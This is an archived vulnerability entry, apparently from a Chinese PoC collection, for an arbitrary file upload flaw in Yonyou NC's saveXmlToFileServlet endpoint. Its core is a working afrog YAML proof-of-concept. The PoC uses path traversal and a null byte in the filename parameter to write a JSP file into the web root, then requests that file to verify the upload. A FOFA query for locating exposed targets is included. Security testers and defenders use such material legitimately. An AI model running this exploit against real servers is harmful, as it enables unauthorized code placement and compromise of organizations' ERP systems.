---
title: 'yonyou-nc-savexmltofileservlet-fileupload: YONYOU NC saveXmlToFIleServlet接口文件上传'
cve: ''
severity: 高危
type: ''
vendor: yonyou
product: Yonyou NC
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-savexmltofileservlet-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/B-s_ROicZVD_lVWOgA0ag2kVb5RgW8_-AsHL-l1AwxKaHNfU77yqc7tvcfjztwAeg7y6cgX6CaZB_4_8jNV6QTBZb4zoZ5boLGlg5en3eQYNZsE93ygQad_EV5uHMEPkpui5Vfq9ZVYFe54c
references:
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3saveXmlToFIleServlet%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2024-6620.html
- https://cn-sec.com/archives/2641002.html
- https://cn-sec.com/archives/3278359.html
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3saveXmlToFIleServlet%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/m0_62828084/article/details/145720536
- https://gitee.com/hxyue/POC1
---

# yonyou-nc-savexmltofileservlet-fileupload: YONYOU NC saveXmlToFIleServlet接口文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B-s_ROicZVD_lVWOgA0ag2kVb5RgW8_-AsHL-l1AwxKaHNfU77yqc7tvcfjztwAeg7y6cgX6CaZB_4_8jNV6QTBZb4zoZ5boLGlg5en3eQYNZsE93ygQad_EV5uHMEPkpui5Vfq9ZVYFe54c) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yonyou NC
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: title="YONYOU NC"

## PoC

```yaml
id: yonyou-nc-savexmltofileservlet-fileupload

info:
  name: YONYOU NC saveXmlToFIleServlet接口文件上传
  author: free2e
  severity: critical
  verified: true
  description: |-
    fofa: title="YONYOU NC"
  reference:
    - https://mp.weixin.qq.com/s/GF6BR3I2k4QJoc7CRy4mfA
  tags: yonyou,fileupload
  created: 2024/05/11

set:
  randfile: randomLowercase(5)
  md5str: md5(randfile)
rules:
  r0:
    request:
      method: POST
      path: /portal/pt/servlet/saveXmlToFileServlet/doPost?pageId=login&filename=..\\..\\..\\webapps\\nc_web\\{{randfile}}.jsp%00
      headers:
        Content-Type: application/octet-stream
      body: "{{md5str}}"
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randfile}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(md5str))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_yonyou-nc-savexmltofileservlet-fileupload-yonyou-nc-savexmltofileservlet接口文件上传.yaml`](../../pocs/2025/2025_yonyou-nc-savexmltofileservlet-fileupload-yonyou-nc-savexmltofileservlet接口文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-savexmltofileservlet-fileupload.yaml
- https://github.com/zan8in/wy876-POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3saveXmlToFIleServlet%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://www.ddpoc.com/DVB-2024-6620.html
- https://cn-sec.com/archives/2641002.html
- https://cn-sec.com/archives/3278359.html
- https://github.com/Sec-Fork/POC-20240918/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%E6%8E%A5%E5%8F%A3saveXmlToFIleServlet%E5%AD%98%E5%9C%A8%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://blog.csdn.net/m0_62828084/article/details/145720536
- https://gitee.com/hxyue/POC1
